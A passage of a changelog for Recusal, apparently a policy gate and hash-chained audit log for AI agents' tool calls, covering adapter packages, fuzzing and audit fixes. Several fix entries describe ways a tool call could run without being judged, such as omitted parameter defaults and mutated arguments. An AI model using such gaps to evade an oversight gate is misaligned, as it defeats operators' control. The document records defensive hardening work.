  async `__call__` or an async generator is refused the same way, and so is a function
  marked with `inspect.markcoroutinefunction`. The policy is no longer consulted for such
  a call, and in the audited loop its entry is one deny for `recusal_unjudgeable_input`,
  where it used to be whatever the policy decided. An ordinary function that returns a
  coroutine or an async generator is now answered as not run, where it used to be
  answered with the object's `repr`; a coroutine that was never started is closed, and
  one that has started is left alone.
- `recusal-openai`: the README and `docs/FRAMEWORKS.md` said a hosted tool call both
  raises in the loop and never reaches it. The provider's record of the call does reach
  the loop, and it raises. They now say so, and say that a remote MCP
  `mcp_approval_request` is not gated: it raises, so it is never approved through the
  gate.

### Added

- Coverage-guided fuzzing of the kernel's untrusted-input seams, with
  [ClusterFuzzLite](https://google.github.io/clusterfuzzlite/) (libFuzzer through
  atheris). Five harnesses under `fuzz/`, each stating the contract it holds its target
  to: the audit log readers, the Claude Code `PreToolUse` hook's event parser, the MCP
  manifest loader, `compute_verdict`, and the reference deny-list. `.github/workflows/fuzz.yml`
  runs them briefly on every pull request that touches the kernel or a harness and for
  longer each week against `main`; the build image is pinned by digest and the build
  downloads nothing. `tests/test_fuzz_harnesses.py` runs the same harnesses on their seeds
  and on deterministic mutations in the ordinary suite, on every supported Python, with a
  negative control showing a harness fails when its target misbehaves. `fuzz/README.md`
  says how to run one locally.
- `recusal-openai` 0.2.0: two keywords, both off by default. A loop that passes neither
  gets the outcome 0.1.1 gave, with three exceptions: the async tool and the returned
  coroutine above, and the text of the `TypeError` for a provider's record, which now
  names the keyword below.
  - `answer_tool_errors=True` (on `gate_function_calls`, `gate_tool_calls`, their audited
    forms and `judge_and_run`). By default a tool that raises still reaches the
    application, after earlier calls in the turn have run, and no later call runs. With
    the keyword the failed call is answered with `` Tool `name` raised <ExceptionClass> ``
    under its own id, the earlier answers are kept, **the calls after it are judged and
    run**, and the traceback goes to the `recusal_openai` logger. The class named is the
    exception's nearest built-in one: never the message, and never a class name an
    application or a library chose.
  - `allow_hosted_records=True` (on `gate_function_calls` and `audited_function_calls`),
    with the public `HOSTED_RECORD_TYPES` and `HOSTED_RECORD_FINISHED`. By default the
    provider's record of a hosted tool call still raises, now with a message that names
    the keyword. With it, a finished `web_search_call`, `file_search_call`,
    `code_interpreter_call`, `image_generation_call`, `mcp_call`, `mcp_list_tools` or
    `compaction` item passes, unjudged, unanswered and off the audit log. A record whose
    status is not finished still raises, and so does every other item type the SDK
    defines, held by a test that reads the SDK's own union.
  - The package's smoke test proves each of these on the installed wheel.
- `recusal-pydantic-ai` now declares complete, framework-compatible function annotations
  and is checked by CI with strict missing-annotation flags, contributed by
  [@hananbahi527](https://github.com/hananbahi527) in
  [#270](https://github.com/philpaz/recusal/pull/270). The package's version is now 0.1.2
  for this change: annotations only, with the same behaviour and the same requirements
  as 0.1.1.
- The weekly latest-framework workflow (`compat.yml`) now also builds each adapter's
  wheel, installs it beside the newest release of its framework and runs its
  `smoke_test.py` from outside the checkout, one row per adapter, with a test that holds
  the rows to the adapter directories on disk. Contributed by
  [@noqt](https://github.com/noqt) in
  [#268](https://github.com/philpaz/recusal/pull/268).

### Removed

- `assets/banner-gate.png`, `assets/banner-ledger.png` and `assets/banner-seal-light.png`:
  three banner variants that no page, test, workflow or package in the repository
  referenced. The banner the README shows, `banner-gate-strip.png` and its light variant,
  is unchanged. The wheel never contained them. The source distribution carries the
  `assets` directory, so the next release's will be smaller by these three files.

## [0.14.1] - 2026-11-14

A PATCH release under `STABILITY.md` that changes no behaviour. The only line that differs
under `recusal/` between 0.14.0 and this release is the version string: the verdict
kernel, the decision path, the audit log, every reason string and every import path are
the files 0.14.0 shipped. It is released so that the page PyPI shows for `recusal`, which
is this repository's README at the time of a release, describes the project as it now
stands: the eight adapter packages (each on PyPI under its own name and version, released
by its own tag), the audited route on every framework gate, and the figures. It also
corrects a link on that page that was relative and so led nowhere on PyPI. Everything
listed below was added to the repository since 0.14.0; the adapter packages among it are
separate distributions and are not part of the `recusal` wheel.

### Added

- All eight adapter packages are on PyPI, each published by `release-adapter.yml` through
  trusted publishing on 2026-11-14 and each checked afterwards by *Verify a published
  adapter release* from the published artifacts alone. Every package was published as
  0.1.0 and then as 0.1.1. The only difference in 0.1.1 is the README, which is the page
  PyPI shows: 0.1.0's said the package was not on PyPI and gave an install-from-repository
  line, and 0.1.1's gives `pip install <package>`. No code changed between them. The
  main README, `adapters/README.md`, `docs/ARCHITECTURE.md` and `docs/COOKBOOK.md` say the
  same, and `tests/test_readme_front_page.py` now fails if any of those places, or any
  adapter's README, goes back to an install-from-repository line or stops naming the
  package's own `pip install`. `adapters/README.md` also records what the first releases
  showed: PyPI accepts one pending publisher at a time for a given repository, workflow
  and environment, so new adapters are registered and released one after another.

- `examples/pydantic_ai_audit.py`: the Pydantic AI audit trail, the second framework gate
  with an audited route (LangGraph was the first). `RecusalAuditedGate(policy, log=log)`
  and `recusal_audited_before_tool_execute(policy, log)` call the plain gate's own
  `_refusal` with the recording arguments passed through to `decide`, so the decision is
  the plain gate's and each call the hook sees, allowed or refused, is one hash-chained
  `AuditLog` entry labeled `pydantic_ai.before_tool_execute` under Pydantic AI's tool call
  id. The entry for a judged call carries the fingerprint of the arguments the tool is
  called with, whatever the policy did to its copy and whatever an earlier capability
  rewrote. A call refused before judgment (arguments the gate cannot detach) is one deny
  entry bound to the call as the model proposed it. An unwritable log or a failing sink
  refuses the call. A call Pydantic AI rejects at validation never reaches the hook: it
  does not run and is not on the log. The plain gate's decisions and reason strings are
  unchanged. From the 2026-11-11 architecture review.
- `examples/openai_responses_audit.py`: the audit trail for the OpenAI loop an application
  owns, both API shapes. `audited_function_calls` (Responses) and `audited_tool_calls`
  (Chat Completions) call the plain gate's own functions with the recording arguments
  passed through to `decide`, so each call the model proposes, run or refused, is one
  hash-chained `AuditLog` entry labeled `openai.responses.function_call` or
  `openai.chat_completions.tool_call` under the API's call id. The entry for a judged
  call carries the fingerprint of the bound invocation the tool is called with, so a
  default the model omitted is recorded at the value that runs. A call refused before
  judgment (invalid JSON, a non-object, an unknown tool, a signature that cannot be
  judged, arguments that do not bind) is one deny entry bound to the arguments as
  proposed. An unwritable log or a failing sink refuses the call. A turn refused as a
  whole raises before anything is judged, runs nothing and writes no entry. The plain
  gate's decisions and reason strings are unchanged.
- `examples/google_adk_audit.py`: the Google ADK audit trail. `audited_agent(agent, policy,
  log)` is `gated_agent` and `audited_plugin(policy, log)` is `RecusalPlugin`, each with a
  `recording` (a new optional argument of `gated_agent`, `recusal_before_tool` and
  `RecusalPlugin`) that passes the recording arguments through to `decide`, so each call
  a gate sees, allowed or refused, is one hash-chained `AuditLog` entry labeled
  `google_adk.before_tool_callback` under the ADK's function call id, for the agent and
  for every sub-agent and agent tool it gates. The entry for a judged call carries the
  fingerprint of the prepared invocation the tool is called with. A call refused before
  judgment, including a plugin that is not the last before-tool seam, is one deny entry
  bound to the arguments as proposed. An unwritable log, a failing sink or a `recording`
  that raises refuses the call. A call another callback answered before the gate ran is
  not on the log. The plain gate's decisions and reason strings are unchanged.
- `examples/openai_agents_audit.py`: the audit trail for OpenAI Agents SDK function tools.
  `audited_agent(agent, policy, log)` is `gated_agent` and `audited_tools(tools, policy,
  log)` is `gate_tools`, each with a `recording` (a new optional argument of both) that
  passes the recording arguments through to `decide`, so each call a guardrail sees,
  allowed or refused, through `Runner.run` or `Runner.run_streamed`, is one hash-chained
  `AuditLog` entry labeled `openai_agents.tool_input_guardrail` under the SDK's tool call
  id. The entry for a judged call carries the fingerprint of the invocation the SDK
  prepared, so a default and a coerced value are recorded as the function receives
  them. A call refused before judgment is one deny entry bound to the arguments as
  proposed. An unwritable log, a failing sink or a `recording` that raises refuses the
  call. A call waiting for approval is recorded when it is about to run; a call a person
  rejected, and a call to a tool the agent does not have (the SDK raises), are not on
  the log. The plain gate's decisions and reason strings are unchanged.
- `examples/openai_agents_mcp_audit.py`: the audit trail for OpenAI Agents SDK MCP tools.
  `audited_agent(agent, policy, log)` is the MCP example's `gated_agent` with a
  `recording` (a new optional argument of `gated_agent`, `gate_mcp_server`,
  `gate_hosted_mcp` and `recusal_approval`), so one hash-chained `AuditLog` covers the
  agent's three seams, each under its own surface label. A local server's entry is
  labeled `openai_agents.mcp.call_tool`, names the server as `control.mcp_server`, is
  bound to the arguments the server receives, and carries no call id, because the SDK
  hands `call_tool` none. A hosted approval's entry is labeled
  `openai_agents.hosted_mcp.approval` under the approval request's id; it records
  Recusal's decision, not what the tool's own approval callback then answered. An
  unwritable log, a failing sink or a `recording` that raises refuses the call or
  rejects the approval. A server is a shared connection and carries one recording:
  gating it again with another is refused, as another policy is. The plain gate's
  decisions and reason strings are unchanged.
- `examples/langchain_agent_audit.py`: the audit trail for a LangChain `create_agent`
  agent. `audited_gate_middleware(policy, log)` and `audited_agate_middleware(policy, log)`
  wrap the LangGraph audited hooks as middleware, so each call the agent proposes,
  allowed or refused, sync or async, is one hash-chained `AuditLog` entry labeled
  `langchain.create_agent` under the tool call id. `recusal_audited_gate` and
  `recusal_audited_agate` in `examples/langgraph_audit.py` take an optional `surface` for
  that label; their default, `langgraph.toolnode`, is unchanged. An argument rewrite by a
  middleware listed after the gate is recorded as rewritten; a middleware listed after
  it that answers in the tool's place leaves the call unjudged and unrecorded, so list
  the gate last.
- `examples/crewai_audit.py`: the CrewAI audit trail, which completes the set: every
  framework gate under `examples/` now has an audited route. `install_audited_hooks(policy,
  log)` is `install_recusal_hooks` with a `recording` (a new optional argument of
  `install_recusal_hooks` and `recusal_before_tool_call`), so each call the before hook
  sees, allowed or refused, is one hash-chained `AuditLog` entry labeled
  `crewai.before_tool_call`. CrewAI's hook context carries no call id, so the entries
  carry none; the agent's role is recorded as `control.crewai_agent`. The entry for a
  judged call carries the fingerprint of the prepared invocation CrewAI executes,
  defaults completed and values validated. A call refused before judgment is one deny
  entry bound to the arguments as proposed. An unwritable log, a failing sink or a
  `recording` that raises blocks the call. A call a hook registered before the gate
  blocked is not on the log. The plain gate's decisions and reason strings are
  unchanged.

- `adapters/pydantic-ai`: the Pydantic AI gate as its own distribution,
  `recusal-pydantic-ai` 0.1.0 (`from recusal_pydantic_ai import RecusalGate,
  RecusalAuditedGate, recusal_before_tool_execute, recusal_audited_before_tool_execute,
  is_gated, SURFACE`). It depends on `recusal>=0.14.0,<1` and
  `pydantic-ai-slim>=2.64.0,<3`, needs Python 3.11+, and was published to PyPI on 2026-11-14. The gate's code moved out of
  `examples/pydantic_ai_gate.py` and `examples/pydantic_ai_audit.py` unchanged, and
  those files now import the package and keep the offline demonstration. One
  difference from the example: `RecusalGate(policy)` requires its policy, where the
  example defaulted to the demonstration SQL policy. Nothing under `recusal/` changed,
  and the kernel declares no dependency on, and imports nothing from, the adapter;
  `tests/test_adapter_packages.py` holds that boundary. A new CI job builds the kernel
  and the adapter with the hash-locked toolchain, installs both wheels in a clean
  environment and runs the adapter's smoke test from outside the checkout.
- `adapters/openai`: the gate for a Responses or Chat Completions loop you own as its own
  distribution, `recusal-openai` 0.1.0 (`from recusal_openai import gate_function_calls,
  gate_tool_calls, judge_and_run, audited_function_calls, audited_tool_calls,
  SURFACE_RESPONSES, SURFACE_CHAT`). It depends on `recusal>=0.14.0,<1` and
  `openai>=3.34.0,<4`, needs Python 3.10+, and was published to PyPI on 2026-11-14. The gate's
  code moved out of `examples/openai_responses_gate.py` and
  `examples/openai_responses_audit.py` unchanged; those files import the package and
  keep the offline demonstration. Nothing under `recusal/` changed. The same locks and
  the same kind of CI job (build, install both wheels, smoke test from outside the
  checkout) cover it.
- `adapters/google-adk`: the Google ADK gate as its own distribution, `recusal-google-adk`
  0.1.0 (`from recusal_google_adk import gated_agent, RecusalPlugin, recusal_before_tool,
  is_gated, audited_agent, audited_plugin, recording, SURFACE`). It depends on
  `recusal>=0.14.0,<1` and `google-adk>=2.13.0,<3`, needs Python 3.11+, and was
  published to PyPI on 2026-11-14. The gate's code moved out of `examples/google_adk_gate.py` and
  `examples/google_adk_audit.py` unchanged; those files import the package and keep the
  offline demonstration. Nothing under `recusal/` changed. The package tables in
  `README.md` and `docs/ARCHITECTURE.md` now list every adapter package, and
  `tests/test_adapter_packages.py` fails if a table and the packages disagree.
- `adapters/openai-agents`: the OpenAI Agents SDK function-tool gate as its own
  distribution, `recusal-openai-agents` 0.1.0 (`from recusal_openai_agents import
  gated_agent, gate_tools, recusal_guardrail, is_gated, audited_agent, audited_tools,
  recording, SURFACE, GUARDRAIL_NAME`). It depends on `recusal>=0.14.0,<1` and
  `openai-agents>=0.24.0,<1`, needs Python 3.10+, and was published to PyPI on 2026-11-14. The
  gate's code moved out of `examples/openai_agents_gate.py` and
  `examples/openai_agents_audit.py` unchanged; those files import the package and keep
  the offline demonstration. `examples/openai_agents_mcp_gate.py`, still an example,
  imports the three helpers it shares with the function-tool gate from the package.
  Nothing under `recusal/` changed.
- `adapters/langgraph`: the LangGraph `ToolNode` gate as its own distribution,
  `recusal-langgraph` 0.1.0 (`from recusal_langgraph import recusal_gate, recusal_agate,
  recusal_audited_gate, recusal_audited_agate, RecusalRefusal, SURFACE`). It depends on
  `recusal>=0.14.0,<1`, `langgraph>=1.2.12,<2` and `langchain-core>=1.6.5,<2`, needs
  Python 3.10+, and was published to PyPI on 2026-11-14. The gate's code moved out of
  `examples/langgraph_gate.py` and `examples/langgraph_audit.py` unchanged; those files
  import the package and keep the offline demonstration. The LangChain `create_agent`
  examples, which wrap the same hooks, are unchanged and reach the package through those
  two files. Nothing under `recusal/` changed.
- `adapters/langchain`: the LangChain `create_agent` middleware as its own distribution,
  `recusal-langchain` 0.1.0 (`from recusal_langchain import gate_middleware,
  agate_middleware, audited_gate_middleware, audited_agate_middleware, SURFACE`). It
  depends on `recusal>=0.14.0,<1`, `recusal-langgraph>=0.1.0,<1` and `langchain>=1.4.3,<2`,
  needs Python 3.10+, and was published to PyPI on 2026-11-14. It adds no decision logic: it
  wraps the public hooks of `recusal-langgraph` as middleware and names its own surface on
  the record. The packaged `gate_middleware(policy)` requires its policy; the example
  keeps the demonstration SQL policy as its default. `tests/test_adapter_packages.py` now
  also holds that an adapter importing another adapter uses that package's top-level
  names only. Nothing under `recusal/` changed.
- `adapters/crewai`: the CrewAI tool-call hooks as their own distribution,
  `recusal-crewai` 0.1.0 (`from recusal_crewai import install_recusal_hooks,
  recusal_before_tool_call, recusal_after_tool_call, install_audited_hooks, recording,
  SURFACE, BLOCKED_PREFIX, PENDING_LIMIT`). It depends on `recusal>=0.14.0,<1` and
  `crewai>=1.15.34,<2`, needs Python 3.10+, and was published to PyPI on 2026-11-14. The gate's
  code moved out of `examples/crewai_gate.py` and `examples/crewai_audit.py` unchanged;
  those files import the package and keep the offline demonstration. The package sets no
  environment variables; turning CrewAI's telemetry off stays in the examples. Nothing
  under `recusal/` changed.
- `adapters/openai-agents-mcp`: the OpenAI Agents SDK MCP gate as its own distribution,
  `recusal-openai-agents-mcp` 0.1.0 (`from recusal_openai_agents_mcp import gated_agent,
  gate_mcp_server, gate_hosted_mcp, recusal_approval, claude_named, is_gated,
  is_gated_mcp_server, is_gated_hosted_mcp, audited_agent, recording, SURFACES`). It
  depends on `recusal>=0.14.0,<1`, `recusal-openai-agents>=0.1.0,<1`,
  `openai-agents>=0.24.0,<1` and `mcp>=2.3.0,<3`, needs Python 3.10+, and was published
  to PyPI on 2026-11-14. The gate's code moved out of `examples/openai_agents_mcp_gate.py` and
  `examples/openai_agents_mcp_audit.py` unchanged. `recusal-openai-agents` gains three
  public names the MCP gate builds on, `refusal`, `unjudgeable` and `duplicate_names`, so
  no adapter imports another's private module. With this every framework gate under
  `examples/` is an installable package. Nothing under `recusal/` changed.
- A release path for the adapter packages, separate from the kernel's.
  `release-adapter.yml` publishes one adapter per GitHub Release whose tag is
  `<package>-v<version>`: the full gate at the release commit, then the adapter's own
  tests with its pinned framework (none may skip), a hash-locked build delegated to the
  reusable `build-adapter-dist.yml` with a smoke test of the built wheel, an SBOM and a
  build-provenance attestation, Sigstore signing, and trusted publishing.
  `verify-adapter-release.yml` checks a published adapter from its artifacts alone, with
  the kernel's own two workflows as negative controls. `tools/adapter_meta.py` resolves
  an adapter from its files and refuses a tag that names no adapter or another version.
  Each adapter's `tested-with.txt` holds the framework pins a release installs, equal to
  the pull request lane's. `adapters/README.md` has the steps. No adapter has been
  released, and the kernel's builder and its signing identity are unchanged.
- The eight adapter packages ship inline types (`py.typed`, `Typing :: Typed`). Each
  adapter's wheel job, and the release build, now type-checks the installed package with
  mypy against its framework's own types, bodies of unannotated functions included.
  Getting there took six typing-only changes in five packages and none in behaviour: an
  `Any`-typed local where the SDK's types cannot follow a runtime check
  (`recusal-openai`, `recusal-google-adk`, `recusal-crewai`,
  `recusal-openai-agents-mcp`), the decorator form of `tool_input_guardrail`, which
  builds the same guardrail (`recusal-openai-agents`), and one `type: ignore` where MCP's
  model takes its error flag by its wire name. Not every function is annotated.
- `tests/test_markdown_links.py`: every link in every tracked Markdown file that points
  into this repository resolves, whether a relative path, an absolute link to the main
  branch, or a heading anchor. All of them did; nothing held it.

### Fixed

- `tests/test_crewai_audit.py`: the end-to-end test of the audit example asserted that
  the refused call was the second entry on the chain. CrewAI runs one turn's tool calls on
  a thread pool, so the entries can land in any order and the test could fail on a correct
  run. It now asserts the refused entry is present and that there are three, without a
  position. No example or package behaviour changed.
- `tests/test_openai_agents_mcp_gate.py`: nothing held that a refused local MCP call
  comes back flagged as an MCP error; deleting the flag went unnoticed. A test now
  holds that a refusal is an error result carrying the reason and an allowed call is
  not. The gate's behaviour is unchanged.

### Changed

- `docs/ENTERPRISE.md`, after a review that found four gaps. It is still a position
  with nothing built. (1) A restore from a backup could revive a revoked or exhausted
  grant, since reconciling in-flight actions sees no lost revocation, reservation or
  activation: new section 6.10 invalidates every restored grant by advancing the epoch
  past every epoch the audit destination holds, and accounts for every action from the
  audit destination's intent events, including actions absent from the backup.
  (2) Failover had a fencing rule and no durability rule: section 6.8 now promotes only
  the most advanced of at least `n - k + 1` listed synchronous standbys, and treats a
  promotion that cannot prove completeness as a restore. (3) The re-send transaction
  omitted the active-policy lock and the state change: section 6.5 spells out the lock
  order, the guarded `OUTCOME_UNKNOWN` to `DISPATCHING` transition and every check.
  (4) One pause flag was described with two scopes: section 6.9 separates a global
  pause, which stops every grant and is now checked by the promotion transaction too,
  from a per-grant admission suspension, with who may set and clear each. Scenarios
  A26, A35, A41, A42 and A43 are rewritten to match and A44 and A45 are new.
  `tests/test_enterprise_doc.py` holds the document to itself: scenario and section
  references resolve, states are the seven defined, every locking transaction states
  one lock order and checks the pause.
- `README.md`: the adapter packages have their own section near the top, *The kernel
  and its adapters*, with a picture of the dependencies, in place of a passage 850 lines
  down. The opening paragraph names the eight packages where it named one LangGraph
  example. The picture, `assets/adapter-map.svg` and its light variant, is generated by
  `tools/render_adapter_map.py` from the adapters' own `pyproject.toml` files, and
  `tests/test_adapter_map.py` fails if the committed files differ from what it prints.
  `adapters/README.md` carries the same dependencies as a Mermaid diagram, held to the
  packages by a test, and `docs/README.md` links the packages.
- `README.md`: a contents line under the badges, and a short note of what is new on
  `main` since the last release, which said the adapters were not on PyPI (they are now) and that the
  kernel package is unchanged. `tests/test_readme_front_page.py` fails when the note's
  version stops being the released one, when its adapter count is wrong, or when the
  places that say the adapters are unpublished stop agreeing. Cutting a release
  therefore means rewriting or removing the note.
- The package tables in `README.md` and `docs/ARCHITECTURE.md` are in package-name
  order.
- `README.md`, *How it works*: the text diagram is a picture, `assets/verdict-pipeline.svg`
  and its light variant, generated by `tools/render_pipeline.py`. Which severity gives
  which verdict is asked of `compute_verdict` at render time and never typed, and
  `tests/test_verdict_pipeline.py` fails if the committed files differ from what the
  generator prints or from what the kernel does.
- `README.md`, *What Recusal does*: a picture of where the gate sits, between the call
  an agent proposes and the tool that would run it, `assets/gate-position.svg` and its
  light variant, generated by `tools/render_gate.py`. What it says the gate does for a
  policy with no objection, a failing finding and a policy that raises is asked of
  `decide` at render time, and `tests/test_gate_position.py` holds it there.
- `README.md`, *Any agent loop*: about 240 lines of per-framework prose moved, word for
  word, to a new page, `docs/FRAMEWORKS.md`, one section per framework. The README keeps
  a table: framework, package, the exact versions tested, the offline examples, and a
  link to that framework's section. `tests/test_framework_gates.py` holds the table to
  the packages, the pins and the example files, and keeps the prose off the home page.
- `README.md`, *Documentation*: a table grouped by what the reader is trying to do, in
  place of a paragraph of links; every document under `docs/` is in it once. A new
  section, *Built to be checked*, states what the project does to hold itself to its
  own rule (tests and where they run, no runtime dependencies, the framework lanes,
  the conformance suite, how releases are made and verified, its own hook, its stated
  limits), each row citing the file that proves it. `tests/test_readme_tables.py`
  checks each row against that file, including the stated test count as a floor.
- `release.yml` runs only for the kernel's own `vX.Y.Z` tags and for a manual
  rehearsal. Every published GitHub Release reaches it, and an adapter's release is
  not a release of `recusal`; before this it would have built the kernel again and
  failed at publish. Nothing about a kernel release changes.
- Documentation: `docs/ARCHITECTURE.md` and `docs/HOWTO.md` list every framework gate's
  audited route with its surface label and call id, `CONTRIBUTING.md` makes the audited
  route part of adding a runtime, `docs/EXTENDING.md` points an adapter author at
  `decide` and `recusal.invocation`, and `SECURITY.md` states that exception text is
  quoted unless `safe_errors` is selected and that an integer-keyed audit entry written
  before 0.14.0 does not verify. `tests/test_audited_routes.py` fails if a framework
  gate has no audited companion or a documented surface label stops matching the code.
- Documentation: `docs/ENTERPRISE.md`, a reference architecture for an isolated
  enterprise deployment (an authenticated broker, immutable prepared actions, budget and
  replay enforced in the database, audit acknowledgement before dispatch, a separate
  executor holding the only business credential), indexed from `docs/README.md`. It is a
  position on how it would be built. Nothing in it is built, deployed or validated, and it
  does not advance the 1.0 criteria in `STABILITY.md`.

## [0.14.0] - 2026-11-11

The two remaining findings of the 2026-11-06 architecture review, and the first
work from the 2026-11-11 review. This is a MINOR release under `STABILITY.md`: it
adds public surface (`safe_errors`, `recusal.invocation`, `decide` importable from
the package, `findings_of` and `identity_getter`) and removes or renames nothing.
Every existing import path resolves to the same object, and without `safe_errors`
every reason string is byte for byte what it was. The verdict kernel, manifest v8
and valid fingerprint bytes are unchanged. Audit entries that are plain JSON with
string keys hash exactly as 0.13.1 hashed them.

### Added

- `safe_errors`, a keyword-only option on `decide`, `run_pretooluse_hook`, `gate_tool_use`
  and `tool_confirmation`, off by default. When a policy, the input fingerprint, the audit
  write, the hook's envelope or the evidence raises an unexpected exception, the reason
  returned to the caller and the finding stored on the audit record have always quoted the
  exception's text, and that text can carry whatever its raiser put in it (a connection
  string, a credential, a row). With `safe_errors=True` a stable code and the exception's
  class name stand in its place: `RECUSAL_POLICY_ERROR`, `RECUSAL_INPUT_BINDING_ERROR`,
  `RECUSAL_AUDIT_UNAVAILABLE`, `RECUSAL_MALFORMED_EVENT` and `RECUSAL_INVALID_EVIDENCE`,
  as in `Recusal failed closed (policy error): RECUSAL_POLICY_ERROR (RuntimeError)`. The
  decision, the severity and the fail-open behavior are identical in both modes, and the
  messages of findings a policy returns are never rewritten. Without the option every
  reason string and every audit record is byte for byte what it was. From the 2026-11-06
  architecture review (P2). A separate destination for the withheld exception detail,
  for operators, is not part of this change.
- `recusal.invocation`, the data-only checks a gate needs in any framework, in one place:
  `supported_annotation`, `json_data`, `unsupported_signature` and `detached`. The CrewAI,
  Google ADK, OpenAI Responses and Pydantic AI gates under `examples/` each carried a copy
  (three of `json_data`, two of `unsupported_signature`, three of `supported_annotation`,
  one of `detached`); they now import these, the code is the code they had, and a test
  refuses a second definition under `examples/`. No gate decides differently. Standard
  library only, and it works on Python 3.9, where the copies needed 3.10. From the
  2026-11-11 architecture review.
- `decide` and `Policy` are importable from the package: `from recusal import decide`. The
  evaluator every runtime's gate calls was reachable only as `recusal.claude_code.decide`,
  a Claude Code address for a function that knows nothing about Claude Code. Both paths
  are the same function, and the old one stays.
- `findings_of` and `identity_getter` in `recusal.claude_code`, public names for the two
  contracts a policy composer shares with the evaluator (the return contract and the
  control-identity lookup). They are the same objects as `_findings_of` and
  `_identity_getter`, which stay. The examples that imported the private names
  (`composed_policies.py`, `openai_agents_mcp_gate.py`) use the public ones, every
  framework gate imports `decide` from `recusal`, and a test refuses an example that
  imports a private name from the package.

### Fixed

- An audit log nobody had touched could fail verification. The entry hash was taken over
  the entry in memory, and a verifier hashes the entry as read back from the file. An
  `action` or `control` value with integer keys, such as `{1: "a", 2: "b", 10: "c"}`,
  sorts 1, 2, 10 in memory and "1", "10", "2" once stored, so `verify_file` and
  `recusal audit verify` reported `content tampered - hash does not match` on an honest
  record while `verify(log.entries)` in the writing process passed. The hash is now taken
  over the stored form of the entry, and the entry `append` returns, keeps in `entries`
  and hands to sinks is that same form (a tuple is a list, a non-JSON object is its text,
  as the file has always held them). An entry with mixed integer and string keys, which
  used to fail the append, is recorded. Every entry that is plain JSON with string keys
  hashes exactly as before, pinned against the hash 0.13.1 wrote, so existing logs verify
  unchanged. A log already written with integer keys by an earlier version still fails
  verification at those entries. From the 2026-11-11 architecture review.

### Changed

- Every framework adapter under `examples/` (LangGraph, LangChain, CrewAI, the OpenAI
  Agents SDK function and MCP tools, the OpenAI Responses and Chat Completions loops,
  Google ADK, Pydantic AI) now calls `decide(..., safe_errors=True)`, and its own outer
  exception handler names the code and the class as well. A policy that raises is still
  refused and nothing runs; the text the model reads changes from
  `Recusal failed closed (policy error): <exception text>` to
  `Recusal failed closed (policy error): RECUSAL_POLICY_ERROR (<ExceptionClass>)`, and the
  audited LangGraph route records the same. The OpenAI Agents gate's "cannot name its
  validated arguments" refusal names the exception class instead of its text. Conformance
  invariant 4 now requires the code and the absence of the exception text on every route.
  The adapters remain examples outside the compatibility perimeter of `STABILITY.md`.
- The deployed hooks select `safe_errors=True` as well: the Claude Code plugin
  (`claude-plugin/scripts/recusal_gate.py`), the gate script `recusal init` writes (both
  postures) and the two example hooks (`examples/claude_code_gate.py`,
  `examples/allowlist_gate.py`). For a plugin user this changes one thing: when the policy
  or the audit write raises, or the event cannot be read, the deny reason Claude reads and
  the audit record name a code and the exception's class instead of quoting the
  exception. Every other reason is unchanged. A gate script already on disk is not
  touched and keeps the previous text until `recusal init` is run again or
  `safe_errors=True` is added to its `run_pretooluse_hook` call; a gate written by this
  version needs this version of the package, since earlier ones do not accept the keyword
  (the launcher refuses every call rather than run a gate that fails to start).
- The Pydantic AI gate (`examples/pydantic_ai_gate.py`) refuses every Enum member before
  the policy runs, on both the capability and the `Hooks` route. Since 0.13.0 it had
  accepted a member whose value was an immutable JSON scalar and handed the same member
  to the policy and to the tool. A member is one shared object, so state its class sets
  on it (an `__init__` that stores `self.payload = {...}`) was shared too, and a buggy
  policy's mutation of that state executed. Passing only `.value` would hide that state
  from the policy while the tool still used it, so the gate refuses instead: `Enum`,
  `IntEnum` and `StrEnum` members, at the top level or nested in a list or dict. This
  narrows what the example accepted. To migrate, declare the parameter as `str` or `int`
  and resolve the Enum inside the tool body. From the 2026-11-06 architecture review
  (P2); the adapter remains an example outside the compatibility perimeter of
  `STABILITY.md`.

## [0.13.1] - 2026-11-09

One integrity fix from the 2026-11-06 architecture review: the LangGraph, LangChain and
CrewAI gates refuse a call whose callable declares a parameter the argument schema
omits, before the policy runs. This is a PATCH release under `STABILITY.md`: the change
is in the adapter examples, outside the compatibility perimeter, and `recusal/` changes
only its version. The verdict kernel, manifest v8 and valid fingerprint bytes are
unchanged. The review's two other findings (Enum members on the Pydantic AI gate and the
model-safe error formatter) are separate work.

### Fixed

- The LangGraph, LangChain and CrewAI gates executed a callable parameter the argument
  schema omitted without judging it: `charge(label, amount=100)` behind a schema that
  declares only `label`, proposed as `{"label": "review"}`, reached the policy as
  `{"label": "review"}` and ran with `amount=100`, on every route (LangGraph sync and
  async, the LangChain middleware on both, the CrewAI Crew runner), and the audited
  LangGraph route bound the fingerprint of that incomplete observation. Python fills a
  parameter the parsed arguments leave out from the callable's own default, after the
  policy has judged, so the callable, not the schema, is the authority on what executes.
  The gates now hold the callable the route executes to the schema: every named parameter
  it declares must be a schema field, a key the host injects, or a name the SDK reserves
  and fills at call time (LangGraph: `callbacks`, `run_manager` and the `RunnableConfig`
  parameter, found as the SDK finds them; CrewAI fills none); any other parameter, and a
  positional-only one, refuses the call before the policy runs, naming the parameter and
  never its default. Declare the parameter in the schema and the same call is judged at the
  value that runs. The LangGraph gate also selects the callable the route runs (the
  `coroutine` on the async route when the tool has one, the class's `_arun` when it
  overrides the default) instead of always `func`, so a default that differs between the
  sync and async implementations is completed from the one that executes. CrewAI inspects
  the application function a stock `Tool` wraps, not the wrapper's `*args, **kwargs`. The
  conformance suite gains invariant 12 (a callable parameter the schema omits refuses
  before judgment) across the three adapters' five routes, with the ungated control. From
  the 2026-11-06 architecture review (P1); the adapters remain examples outside the
  compatibility perimeter of `STABILITY.md`.

## [0.13.0] - 2026-11-05

Two integrity fixes from the company-adoption review: audit appends preserve readable
record boundaries, and adapters separate policy observations from execution arguments.
This is a MINOR release under `STABILITY.md` because `AuditFramingError` is a new named
public exception exported from the package root. The verdict kernel, manifest v8 and
valid fingerprint bytes are unchanged. The broader model-safe error formatter is
separate work; existing general policy-error messages retain their documented plaintext
boundary.

### Fixed

- Two adapter paths handed the policy the live argument dict the tool would then run
  with: the Pydantic AI gate (`examples/pydantic_ai_gate.py`, both the capability and
  the `Hooks` route) and the local MCP server gate
  (`examples/openai_agents_mcp_gate.py`). A policy that gathered passing evidence for
  `SELECT` and then, by a bug, wrote `DELETE` into that dict had the tool run `DELETE`,
  through the real Runner on the MCP route. The policy now judges detached arguments
  and the tool runs with the dict itself, as the Responses, Chat, LangGraph, LangChain,
  Google ADK and CrewAI gates already did. The MCP gate deep-copies JSON arguments;
  Pydantic AI detaches JSON containers by construction and accepts Enum members only
